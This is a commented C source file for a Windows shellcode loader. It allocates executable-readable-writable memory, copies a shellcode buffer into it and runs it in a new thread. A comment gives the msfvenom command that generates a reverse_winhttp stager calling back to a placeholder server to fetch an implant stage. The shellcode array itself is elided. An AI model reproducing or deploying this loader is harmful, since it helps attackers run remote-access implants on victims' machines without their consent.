/* Import the windows.h library to access:
 * - VirtualAlloc
 * - RtlMoveMemory
 * - CreateThread
 * - WaitForSingleObject */
#include <windows.h>

int main() {
	/* Generate a stager:
	 * msfvenom -p windows/x64/custom/reverse_winhttp LHOST=<server_ip>
	 * LPORT=<server_port> LURI='<implant_stage_id_url>' -f c */
	...

	/* Calculate the size of buf and store in buf_size to be used by:
	 * - VirtualAlloc
	 * - RtlMoveMemory */
	SIZE_T buf_size = sizeof(buf);

	/* VirtualAlloc:
	 * - lpAddress: NULL (system chooses)
	 * - dwSize: buf_size (size of shellcode)
	 * - flAllocationType: 0x00001000 (MEM_COMMIT)
	 * - flProtect: 0x40 (PAGE_EXECUTE_READWRITE) */
	LPVOID addr = VirtualAlloc(NULL, buf_size, 0x1000, 0x40);

	/* RtlMoveMemory:
	 * - Destination: addr (our allocated memory)
	 * - Source: buf (our shellcode array)
	 * - Length: buf_size (amount to copy) */
	RtlMoveMemory(addr, buf, buf_size);

	/* CreateThread:
	 * - lpThreadAttributes: NULL (default)
	 * - dwStackSize: 0 (default)
	 * - lpStartAddress: addr (our shellcode)
	 * - lpParameter: NULL (no parameters)
	 * - dwCreationFlags: 0 (run immediately)
	 * - lpThreadId: NULL (we don't need this) */
	HANDLE hHandle = CreateThread(NULL, 0, addr, NULL, 0, NULL);

	/* WaitForSingleObject:
	 * - hHandle: hHandle (thread handle)
	 * - dwMilliseconds: INFINITE (0xFFFFFFFF) */
	WaitForSingleObject(hHandle, 0xFFFFFFFF);

	return 0;
}